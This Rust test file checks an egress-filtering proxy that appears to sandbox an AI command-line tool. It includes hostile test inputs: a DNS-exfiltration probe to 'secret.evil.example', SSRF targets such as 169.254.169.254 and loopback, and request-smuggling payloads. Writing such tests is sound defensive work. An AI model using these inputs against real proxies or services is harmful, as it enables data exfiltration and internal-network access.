// SPDX-License-Identifier: GPL-3.0-or-later
//! The wall's proxy (D-168) with servers of the test behind it: what a program
//! gets, what goes on, and what is looked up. The sandbox around it is tested
//! in `termos-cli/tests/wall.rs`.

use std::collections::HashMap;
use std::io;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use futures_util::future::BoxFuture;
use termos_ai::wall::lists::CLAUDE;
use termos_ai::wall::next::Next;
use termos_ai::wall::{Asks, Door, Mode, Nobody, Outside, Rules, Said, Wall, serve_at};
use termos_core::hosts::{HostRule, Target};
use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
use tokio::net::{TcpListener, TcpStream};
use tokio::time::timeout;

/// A server that keeps all that it is sent, answers a request once it is whole
/// and whatever comes after it, and never ends a connection by itself:
/// `Connection: close` or not.
struct Server {
    at: SocketAddr,
    got: Arc<Mutex<Vec<String>>>,
}

impl Server {
    async fn new(answer: &'static str) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let at = listener.local_addr().expect("addr");
        let got = Arc::new(Mutex::new(Vec::new()));
        let all = Arc::clone(&got);
        tokio::spawn(async move {
            loop {
                let (mut s, _) = listener.accept().await.expect("accept");
                let all: Arc<Mutex<Vec<String>>> = Arc::clone(&all);
                let n = {
                    let mut all = all.lock().expect("lock");
                    all.push(String::new());
                    all.len() - 1
                };
                tokio::spawn(async move {
                    let mut buf = [0; 4096];
                    while let Ok(len @ 1..) = s.read(&mut buf).await {
                        let part = String::from_utf8_lossy(&buf[..len]).into_owned();
                        let whole = {
                            let mut all = all.lock().expect("lock");
                            all[n].push_str(&part);
                            is_whole(&all[n])
                        };
                        if whole && s.write_all(answer.as_bytes()).await.is_err() {
                            break;
                        }
                    }
                });
            }
        });
        Self { at, got }
    }

    fn got(&self) -> Vec<String> {
        self.got.lock().expect("lock").clone()
    }
}

/// The head, and as much after it as that says. (It can come in pieces.)
fn is_whole(request: &str) -> bool {
    let Some((head, body)) = request.split_once("\r\n\r\n") else {
        return false;
    };
    let length = head
        .lines()
        .find_map(|l| l.strip_prefix("Content-Length: "));
    body.len() >= length.map_or(0, |n| n.parse().expect("a length"))
}

const HI: &str = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nhi";

/// Another internet: names with their answers, one after another, and where
/// addresses are really.
#[derive(Default)]
struct Net {
    names: HashMap<&'static str, Vec<Vec<IpAddr>>>,
    servers: HashMap<IpAddr, SocketAddr>,
    mine: Vec<IpAddr>,
    asked: Mutex<Vec<String>>,
    connected: Mutex<Vec<SocketAddr>>,
}

fn ip(text: &str) -> IpAddr {
    text.parse().expect("an address")
}

const PUBLIC: IpAddr = IpAddr::V4(Ipv4Addr::new(192, 0, 2, 1));

impl Net {
    fn name(mut self, name: &'static str, answers: &[&[&str]]) -> Self {
        let all = answers.iter().map(|a| a.iter().map(|t| ip(t)).collect());
        self.names.insert(name, all.collect());
        self
    }

    /// `at` is `server`.
    fn server(mut self, at: IpAddr, server: SocketAddr) -> Self {
        self.servers.insert(at, server);
        self
    }

    fn asked(&self) -> Vec<String> {
        self.asked.lock().expect("lock").clone()
    }

    fn connected(&self) -> Vec<SocketAddr> {
        self.connected.lock().expect("lock").clone()
    }
}

impl Outside for Net {
    fn look_up<'a>(&'a self, name: &'a str) -> BoxFuture<'a, io::Result<Vec<IpAddr>>> {
        let before = {
            let mut asked = self.asked.lock().expect("lock");
            asked.push(name.to_owned());
            asked.iter().filter(|a| *a == name).count() - 1
        };
        let answers = self.names.get(name);
        let answer = answers.and_then(|a| a.get(before).or(a.last())).cloned();
        Box::pin(std::future::ready(
            answer.ok_or_else(|| io::ErrorKind::NotFound.into()),
        ))
    }

    fn connect(&self, to: SocketAddr) -> BoxFuture<'_, io::Result<TcpStream>> {
        self.connected.lock().expect("lock").push(to);
        // This computer's own are where they are.
        let real = if to.ip().is_loopback() {
            Some(to)
        } else {
            self.servers.get(&to.ip()).copied()
        };
        Box::pin(async move {
            match real {
                Some(real) => TcpStream::connect(real).await,
                None => Err(io::ErrorKind::ConnectionRefused.into()),
            }
        })
    }

    fn is_mine(&self, ip: IpAddr) -> bool {
        self.mine.contains(&ip)
    }
}

/// A wall over `net`, with `claude-hosts` like these.
struct Fixture {
    wall: Wall,
    at: SocketAddr,
    doors: Vec<SocketAddr>,
    net: Arc<Net>,
}

struct Wants<'a> {
    hosts: &'a [&'a str],
    vars: &'a [(&'a str, &'a str)],
    mode: Mode,
    /// Where each door leads.
    doors: &'a [SocketAddr],
    asks: Arc<dyn Asks>,
}

impl Default for Wants<'_> {
    fn default() -> Self {
        Self {
            hosts: &[],
            vars: &[],
            mode: Mode::Listed,
            doors: &[],
            asks: Arc::new(Nobody),
        }
    }
}

fn wall(net: Net, wants: Wants<'_>) -> Fixture {
    let listen = || {
        let l = std::net::TcpListener::bind("127.0.0.1:0").expect("bind");
        l.set_nonblocking(true).expect("nonblocking");
        l
    };
    let listeners: Vec<_> = (0..=wants.doors.len()).map(|_| listen()).collect();
    let at: Vec<SocketAddr> = listeners
        .iter()
        .map(|l| l.local_addr().expect("addr"))
        .collect();
    let doors = wants.doors.iter().zip(&at[1..]).map(|(to, at)| Door {
        inside: *at,
        outside: vec![*to],
    });
    let get = |n: &str| {
        let v = wants.vars.iter().find(|(k, _)| *k == n);
        v.map(|(_, v)| (*v).into())
    };
    let rules = Rules {
        own: CLAUDE,
        users: wants
            .hosts
            .iter()
            .map(|h| HostRule::parse(h).expect("a rule"))
            .collect(),
        doors: doors.collect(),
        mode: wants.mode,
        next: Next::of(&get).expect("usable"),
    };
    let net = Arc::new(net);
    let outside: Arc<dyn Outside> = Arc::clone(&net) as _;
    Fixture {
        wall: serve_at(listeners, rules, wants.asks, outside),
        at: at[0],
        doors: at[1..].to_vec(),
        net,
    }
}

impl Fixture {
    async fn connect(&self) -> TcpStream {
        TcpStream::connect(self.at).await.expect("the wall listens")
    }

    /// All that comes back for `ask`, up to the connection's end.
    async fn ask(&self, ask: &str) -> String {
        let mut s = self.connect().await;
        s.write_all(ask.as_bytes()).await.expect("write");
        let mut all = Vec::new();
        let end = timeout(LONG, s.read_to_end(&mut all)).await;
        // Not a hard one: on some systems that takes the answer with it.
        end.expect("the connection ends").expect("in order");
        String::from_utf8_lossy(&all).into_owned()
    }

    async fn first_line(&self, ask: &str) -> String {
        let all = self.ask(ask).await;
        all.lines().next().unwrap_or_default().to_owned()
    }

    /// A tunnel to `to`, which has to come about.
    async fn tunnel(&self, to: &str) -> TcpStream {
        let mut s = self.connect().await;
        s.write_all(connect(to).as_bytes()).await.expect("write");
        let yes = "HTTP/1.1 200 Connection established\r\n\r\n";
        assert_eq!(read(&mut s, yes.len()).await, yes);
        s
    }

    fn refused(&self) -> Vec<(String, u32)> {
        self.wall.found().refused
    }
}

fn connect(to: &str) -> String {
    format!("CONNECT {to} HTTP/1.1\r\nHost: {to}\r\n\r\n")
}

/// What still comes. The end can be a hard one.
async fn to_the_end(s: &mut TcpStream) -> Vec<u8> {
    let mut all = Vec::new();
    let end = timeout(LONG, s.read_to_end(&mut all)).await;
    let _ = end.expect("the connection ends");
    all
}

/// Where something does not happen at all.
const LONG: Duration = Duration::from_secs(60);

async fn read(s: &mut TcpStream, len: usize) -> String {
    let mut buf = vec![0; len];
    let got = timeout(LONG, s.read_exact(&mut buf)).await;
    got.expect("something comes").expect("as many bytes");
    String::from_utf8_lossy(&buf).into_owned()
}

/// A question for a name can carry data out.
#[tokio::test]
async fn a_refused_name_is_never_looked_up() {
    let net = Net::default().name("secret.evil.example", &[&["192.0.2.1"]]);
    let f = wall(net, Wants::default());
    let no = "HTTP/1.1 403 TermOS: secret.evil.example is not an allowed address";
    for ask in [
        connect("secret.evil.example:443"),
        connect("SECRET.evil.example.:443"),
        "GET http://secret.evil.example/x HTTP/1.1\r\n\r\n".into(),
        // With a body that nobody reads the answer comes all the same.
        format!(
            "POST http://secret.evil.example/ HTTP/1.1\r\nContent-Length: 200000\r\n\r\n{}",
            "x".repeat(200_000)
        ),
    ] {
        let all = f.ask(&ask).await;
        assert!(all.starts_with(no), "{all}");
        assert!(all.ends_with("\r\n\r\nTermOS: secret.evil.example is not an allowed address\n"));
    }
    assert_eq!(f.net.asked(), Vec::<String>::new());
    assert_eq!(f.refused(), [("secret.evil.example".into(), 4)]);

    // What it needs is there, on the web's ports.
    let bad = f.first_line(&connect("api.anthropic.com:22")).await;
    assert!(
        bad.contains("403 TermOS: api.anthropic.com:22 is not"),
        "{bad}"
    );
    f.ask(&connect("downloads.claude.ai:443")).await;
    let found = f.wall.found();
    assert!(found.quiet.contains("downloads.claude.ai"), "{found:?}");
    assert_eq!(found.refused.len(), 2, "{found:?}");
}

/// Says what it is told to, and keeps what it was asked.
struct User {
    says: Vec<(&'static str, Said)>,
    asked: Mutex<Vec<String>>,
}

impl Asks for User {
    fn ask<'a>(&'a self, to: &'a Target, leads_to: Option<IpAddr>) -> BoxFuture<'a, Said> {
        let what = match leads_to {
            Some(ip) => format!("{to} at {ip}"),
            None => to.to_string(),
        };
        let said = self.says.iter().find(|(w, _)| *w == what);
        let said = said.unwrap_or_else(|| panic!("asked for {what}")).1;
        self.asked.lock().expect("lock").push(what);
        Box::pin(std::future::ready(said))
    }
}

/// Before a name is looked up, and again where it leads into their own network;
/// a number says that at once.
#[tokio::test]
async fn the_user_is_asked_before_a_name_is_looked_up() {
    let server = Server::new(HI).await;
    let own = ip("10.0.0.5");
    let net = Net::default()
        .name("new.example", &[&["192.0.2.1"]])
        .name("own.example", &[&["10.0.0.5"]])
        .name("trick.example", &[&["10.0.0.5"]])
        .server(PUBLIC, server.at)
        .server(own, server.at);
    let user = Arc::new(User {
        says: vec![
            ("new.example", Said::Yes),
            ("no.example", Said::No(None)),
            ("later.example", Said::No(Some("is being asked for"))),
            ("own.example", Said::Yes),
            ("own.example at 10.0.0.5", Said::Yes),
            ("trick.example", Said::Yes),
            ("trick.example at 10.0.0.5", Said::No(None)),
            ("10.0.0.5 at 10.0.0.5", Said::Yes),
            ("10.0.0.6 at 10.0.0.6", Said::No(None)),
        ],
        asked: Mutex::default(),
    });
    let f = wall(
        net,
        Wants {
            asks: Arc::clone(&user) as _,
            ..Wants::default()
        },
    );
    for (to, line) in [
        ("new.example", "200 Connection established"),
        (
            "no.example",
            "403 TermOS: no.example is not an allowed address",
        ),
        (
            "later.example",
            "403 TermOS: later.example is being asked for",
        ),
        ("own.example", "200 Connection established"),
        (
            "trick.example",
            "403 TermOS: trick.example leads into the user's own network, which is not allowed",
        ),
        ("10.0.0.5", "200 Connection established"),
        ("10.0.0.6", "403 TermOS: 10.0.0.6 is not an allowed address"),
    ] {
        let mut s = f.connect().await;
        let ask = connect(&format!("{to}:443"));
        s.write_all(ask.as_bytes()).await.expect("write");
        let want = format!("HTTP/1.1 {line}\r\n");
        assert_eq!(read(&mut s, want.len()).await, want);
    }
    // Nobody is asked about this computer.
    for to in ["localhost:5173", "169.254.169.254:80"] {
        let line = f.first_line(&connect(to)).await;
        assert!(line.contains("never allowed"), "{line}");
    }
    assert_eq!(
        f.net.asked(),
        ["new.example", "own.example", "trick.example"]
    );
    let asked = user.asked.lock().expect("lock").clone();
    let all: Vec<&str> = user.says.iter().map(|(w, _)| *w).collect();
    assert_eq!(asked, all, "each once, in this order");
}

/// A yes to one machine of the own network is none to the others that the same
/// name leads to, now or later: whoever has the name says where that is.
#[tokio::test]
async fn a_yes_is_for_the_machine_that_was_named() {
    let server = Server::new(HI).await;
    let net = Net::default()
        .name(
            "many.example",
            &[
                &["10.0.0.9", "10.0.0.5"],
                &["10.0.0.5", "10.0.0.9"],
                &["10.0.0.9"],
            ],
        )
        .server(ip("10.0.0.5"), server.at)
        .server(ip("10.0.0.9"), server.at);
    let user = Arc::new(User {
        says: vec![
            ("many.example", Said::Yes),
            ("many.example at 10.0.0.5", Said::Yes),
            ("many.example at 10.0.0.9", Said::No(None)),
        ],
        asked: Mutex::default(),
    });
    let f = wall(
        net,
        Wants {
            asks: Arc::clone(&user) as _,
            ..Wants::default()
        },
    );
    // In whichever order they come.
    for line in ["HTTP/1.1 200", "HTTP/1.1 200", "HTTP/1.1 403"] {
        let mut s = f.connect().await;
        let ask = connect("many.example:443");
        s.write_all(ask.as_bytes()).await.expect("write");
        assert_eq!(read(&mut s, line.len()).await, line);
    }
    let to = SocketAddr::from(([10, 0, 0, 5], 443));
    assert_eq!(f.net.connected(), [to, to]);
}

#[tokio::test]
async fn an_allowed_host_is_reached_at_the_address_that_was_judged() {
    let server = Server::new(HI).await;
    // The second answer is this computer.
    let net = Net::default()
        .name("a.example", &[&["192.0.2.1"], &["127.0.0.1"]])
        .server(PUBLIC, server.at);
    let hosts = &["a.example"];
    let f = wall(
        net,
        Wants {
            hosts,
            ..Wants::default()
        },
    );
    let mut s = f.tunnel("a.example:443").await;
    s.write_all(b"\x16x\r\n\r\n").await.expect("write");
    assert_eq!(read(&mut s, HI.len()).await, HI);
    assert_eq!(f.net.asked(), ["a.example"], "once for a connection");
    let at = SocketAddr::new(PUBLIC, 443);
    assert_eq!(f.net.connected(), [at]);

    let said = f.first_line(&connect("a.example:443")).await;
    assert!(
        said.contains("403") && said.contains("never allowed"),
        "{said}"
    );
    assert!(!said.contains("127.0.0.1"), "for the user alone: {said}");
    assert_eq!(f.net.connected(), [at]);
    let found = f.wall.found();
    assert_eq!(found.never, [("a.example".into(), Some(ip("127.0.0.1")))]);
}

#[tokio::test]
async fn a_name_that_leads_here_is_refused() {
    let net = |answer: &[&str]| {
        let mut net = Net::default().name("a.example", &[answer]);
        net.mine = vec![ip("192.0.2.9"), ip("10.0.0.9")];
        net
    };
    for (answer, allowed) in [
        (&["127.0.0.1"][..], false),
        (&["::1"], false),
        (&["::ffff:127.0.0.1"], false),
        (&["64:ff9b::7f00:1"], false),
        (&["0.0.0.0"], false),
        (&["169.254.169.254"], false),
        // One bad one beside a good one.
        (&["192.0.2.1", "127.0.0.1"], false),
        (&["192.0.2.1"], true),
        // Their own network is the user's to allow; and they did.
        (&["10.0.0.5"], true),
        (&["192.0.2.9"], true),
    ] {
        let hosts = &["a.example"];
        let f = wall(
            net(answer),
            Wants {
                hosts,
                ..Wants::default()
            },
        );
        let said = f.first_line(&connect("a.example:443")).await;
        // Nobody is there.
        let number = if allowed { "502" } else { "403" };
        assert!(said.contains(number), "{answer:?}: {said}");
        assert_eq!(!f.net.connected().is_empty(), allowed, "{answer:?}");
    }
    // What the CLI needs opens nothing in there.
    for (answer, why) in [
        ("10.0.0.5", "the user's own network"),
        ("fd12::1", "the user's own network"),
        // An address of this computer, whichever it is.
        ("192.0.2.9", "the user's own network"),
        ("10.0.0.9", "the user's own network"),
    ] {
        let mut net = net(&[]);
        net.names.insert("claude.ai", vec![vec![ip(answer)]]);
        let f = wall(net, Wants::default());
        let said = f.first_line(&connect("claude.ai:443")).await;
        assert!(said.contains(why), "{answer}: {said}");
        assert!(f.net.connected().is_empty());
        let found = f.wall.found();
        assert_eq!(found.inward, [("claude.ai".into(), ip(answer))]);
    }
}

/// By its number as well, in the user's list or not.
#[tokio::test]
async fn this_computer_is_no_address() {
    let server = Server::new(HI).await;
    let port = server.at.port();
    let hosts = &[
        "127.0.0.1",
        "localhost",
        "[::1]",
        "169.254.169.254",
        "0.0.0.0",
    ];
    let f = wall(
        Net::default(),
        Wants {
            hosts,
            ..Wants::default()
        },
    );
    for host in [
        "127.0.0.1",
        "localhost",
        "x.localhost",
        "[::1]",
        "[::ffff:127.0.0.1]",
        "0.0.0.0",
        "169.254.169.254",
    ] {
        let said = f.first_line(&connect(&format!("{host}:{port}"))).await;
        assert!(said.starts_with("HTTP/1.1 403"), "{host}: {said}");
    }
    // The log must not say that an entry in a list would help.
    let unlisted = wall(Net::default(), Wants::default());
    unlisted.ask(&connect("169.254.169.254:80")).await;
    let found = unlisted.wall.found();
    assert!(
        found.refused.is_empty() && found.never.len() == 1,
        "{found:?}"
    );
    let said = f.first_line(&connect("127.1:443")).await;
    assert!(said.starts_with("HTTP/1.1 400"), "{said}");
    assert!(f.net.connected().is_empty() && f.net.asked().is_empty());
    assert!(server.got().is_empty());
}

/// Which could be for any host behind the same proxy.
#[tokio::test]
async fn a_second_request_on_the_connection_goes_nowhere() {
    let first = "POST http://a.example/one HTTP/1.1\r\nConnection: keep-alive\r\nContent-Length: 5\r\n\r\nhello";
    let second = "GET http://evil.example/two HTTP/1.1\r\nHost: evil.example\r\n\r\n";
    for next in [false, true] {
        let server = Server::new(HI).await;
        let proxy = format!("http://{}", server.at);
        let vars: &[_] = &[("http_proxy", proxy.as_str())];
        let net = Net::default()
            .name("a.example", &[&["192.0.2.1"]])
            .server(PUBLIC, server.at);
        let f = wall(
            net,
            Wants {
                hosts: &["a.example"],
                vars: if next { vars } else { &[] },
                ..Wants::default()
            },
        );
        // After the answer, which a server that goes on would wait for.
        let mut s = f.connect().await;
        s.write_all(first.as_bytes()).await.expect("write");
        assert_eq!(read(&mut s, HI.len()).await, HI);
        s.write_all(second.as_bytes()).await.expect("write");
        let more = to_the_end(&mut s).await;
        assert!(more.is_empty(), "{more:?}");
        // Right behind it.
        let both = f.first_line(&format!("{first}{second}")).await;
        assert!(both.contains("400 TermOS: more than one request"), "{both}");
        // In its body, as far as it is told.
        let hidden = first.replace("5\r\n\r\nhello", "4\r\n\r\nhello");
        assert!(f.first_line(&hidden).await.contains("400"));

        let whole = if next { "http://a.example" } else { "" };
        let want = format!(
            "POST {whole}/one HTTP/1.1\r\nHost: a.example\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello"
        );
        assert_eq!(server.got(), [want]);
        assert_eq!(f.net.asked().is_empty(), next, "the next proxy looks it up");
    }
}

#[tokio::test]
async fn the_next_proxy_gets_its_password() {
    let proxy = Server::new("HTTP/1.1 200 Fine\r\nX: y\r\n\r\nearly").await;
    let url = format!("http://me:CANARY@{}", proxy.at);
    let vars = &[
        ("HTTPS_PROXY", url.as_str()),
        ("NO_PROXY", "direct.example 192.0.2.0/24"),
    ];
    let direct = Server::new(HI).await;
    let net = Net::default()
        .name("direct.example", &[&["192.0.2.1"]])
        .server(PUBLIC, direct.at);
    let f = wall(
        net,
        Wants {
            hosts: &["a.example", "direct.example", "192.0.2.1", "10.0.0.5"],
            vars,
            ..Wants::default()
        },
    );
    let mut s = f.tunnel("a.example:443").await;
    // What came with the proxy's yes is the server's.
    assert_eq!(read(&mut s, 5).await, "early");
    assert_eq!(
        proxy.got(),
        [
            "CONNECT a.example:443 HTTP/1.1\r\nHost: a.example:443\r\nProxy-Authorization: Basic bWU6Q0FOQVJZ\r\n\r\n"
        ]
    );
    // It looks names up; numbers are judged here.
    assert!(f.net.asked().is_empty());
    for own in ["localhost:443", "127.0.0.1:443"] {
        assert!(f.first_line(&connect(own)).await.contains("403"), "{own}");
    }
    assert!(
        f.first_line(&connect("b.example:443"))
            .await
            .contains("403")
    );
    assert_eq!(proxy.got().len(), 1);

    // Not for these, and they do not see the password.
    for to in ["direct.example:443", "192.0.2.1:443"] {
        let mut s = f.tunnel(to).await;
        s.write_all(b"hello\r\n\r\n").await.expect("write");
        assert_eq!(read(&mut s, HI.len()).await, HI);
    }
    assert_eq!(direct.got(), ["hello\r\n\r\n", "hello\r\n\r\n"]);

    // One that says no is named, not what it said.
    let no = Server::new("HTTP/1.1 407 CANARY\r\n\r\n").await;
    let url = format!("http://{}", no.at);
    let f = wall(
        Net::default(),
        Wants {
            hosts: &["a.example"],
            vars: &[("https_proxy", &url)],
            ..Wants::default()
        },
    );
    let said = f.first_line(&connect("a.example:443")).await;
    let want = "HTTP/1.1 502 TermOS: a.example cannot be reached: your proxy answered 407";
    assert_eq!(said, want);
    assert!(f.refused().is_empty());
}

/// Bytes that come with the request belong to the server behind it.
#[tokio::test]
async fn what_comes_early_is_passed_on() {
    let server = Server::new(HI).await;
    let net = Net::default()
        .name("a.example", &[&["192.0.2.1"]])
        .server(PUBLIC, server.at);
    let f = wall(
        net,
        Wants {
            hosts: &["*.example"],
            ..Wants::default()
        },
    );
    // Another name in there is the limit of it: nobody looks inside.
    let ask = format!("{}hello evil.example\r\n\r\n", connect("a.example:443"));
    let mut s = f.connect().await;
    s.write_all(ask.as_bytes()).await.expect("write");
    let yes = "HTTP/1.1 200 Connection established\r\n\r\n".to_owned() + HI;
    assert_eq!(read(&mut s, yes.len()).await, yes);
    assert_eq!(server.got(), ["hello evil.example\r\n\r\n"]);
}

#[tokio::test]
async fn a_door_is_a_port_of_this_computer() {
    let server = Server::new(HI).await;
    let f = wall(
        Net::default(),
        Wants {
            doors: &[server.at],
            ..Wants::default()
        },
    );
    let mut s = TcpStream::connect(f.doors[0]).await.expect("the door");
    s.write_all(b"one\r\n\r\n").await.expect("write");
    assert_eq!(read(&mut s, HI.len()).await, HI);
    // A program that asks the proxy for it comes to the same place.
    let port = f.doors[0].port();
    for host in ["127.0.0.1", "localhost"] {
        let mut s = f.tunnel(&format!("{host}:{port}")).await;
        s.write_all(b"two\r\n\r\n").await.expect("write");
        assert_eq!(read(&mut s, HI.len()).await, HI);
    }
    assert_eq!(server.got().len(), 3);
    // Not to the port that the server has out here.
    let real = connect(&server.at.to_string());
    assert!(f.first_line(&real).await.contains("403"));
}

#[tokio::test]
async fn a_record_lets_all_through_and_names_it() {
    let server = Server::new(HI).await;
    let net = Net::default()
        .name("a.example", &[&["192.0.2.1"]])
        .name("own.example", &[&["10.0.0.5"]])
        .name("here.example", &[&["127.0.0.1"]])
        .name("claude.ai", &[&["192.0.2.1"]])
        .name("downloads.claude.ai", &[&["192.0.2.1"]])
        .server(ip("10.0.0.5"), server.at)
        .server(PUBLIC, server.at);
    let f = wall(
        net,
        Wants {
            mode: Mode::Record,
            ..Wants::default()
        },
    );
    for to in [
        "a.example:443",
        "a.example:80",
        "own.example:8443",
        "claude.ai:443",
        "downloads.claude.ai:443",
    ] {
        f.tunnel(to).await;
    }
    // But for what is never right.
    assert!(
        f.first_line(&connect("here.example:443"))
            .await
            .contains("403")
    );
    let found = f.wall.found();
    let want = [("a.example".to_owned(), 2), ("own.example:8443".into(), 1)];
    assert_eq!(found.reached, want);
    assert!(found.refused.is_empty() && found.quiet.is_empty() && found.never.len() == 1);
}

#[tokio::test]
async fn an_ended_wall_ends_its_connections() {
    let server = Server::new(HI).await;
    let net = Net::default()
        .name("a.example", &[&["192.0.2.1"]])
        .server(PUBLIC, server.at);
    let f = wall(
        net,
        Wants {
            hosts: &["a.example"],
            ..Wants::default()
        },
    );
    let mut s = f.tunnel("a.example:443").await;
    let at = f.at;
    drop(f);
    assert!(to_the_end(&mut s).await.is_empty());
    assert!(TcpStream::connect(at).await.is_err());
}

/// The clock goes on by itself while everybody waits.
#[tokio::test(start_paused = true)]
async fn a_slow_head_ends() {
    let f = wall(Net::default(), Wants::default());
    let said = f.ask("CONNECT a.example:443 HTT").await;
    assert!(said.starts_with("HTTP/1.1 408 "), "{said}");
}

/// macOS lets a process have fewer files open than this needs.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn too_many_connections_wait() {
    use termos_ai::wall::MOST_OPEN;
    let server = Server::new(HI).await;
    let net = Net::default()
        .name("a.example", &[&["192.0.2.1"]])
        .server(PUBLIC, server.at);
    let f = wall(
        net,
        Wants {
            hosts: &["a.example"],
            ..Wants::default()
        },
    );
    let mut open = Vec::new();
    for _ in 0..MOST_OPEN {
        open.push(f.tunnel("a.example:443").await);
    }
    let mut one_more = f.connect().await;
    let ask = connect("a.example:443");
    one_more.write_all(ask.as_bytes()).await.expect("write");
    // Everything that could run has run by the time these have an answer.
    for s in &mut open {
        s.write_all(b"x\r\n\r\n").await.expect("write");
        read(s, HI.len()).await;
    }
    assert_eq!(f.net.connected().len(), MOST_OPEN);
    open.pop();
    assert!(read(&mut one_more, 12).await.ends_with("200"));
    assert_eq!(f.net.connected().len(), MOST_OPEN + 1);
}
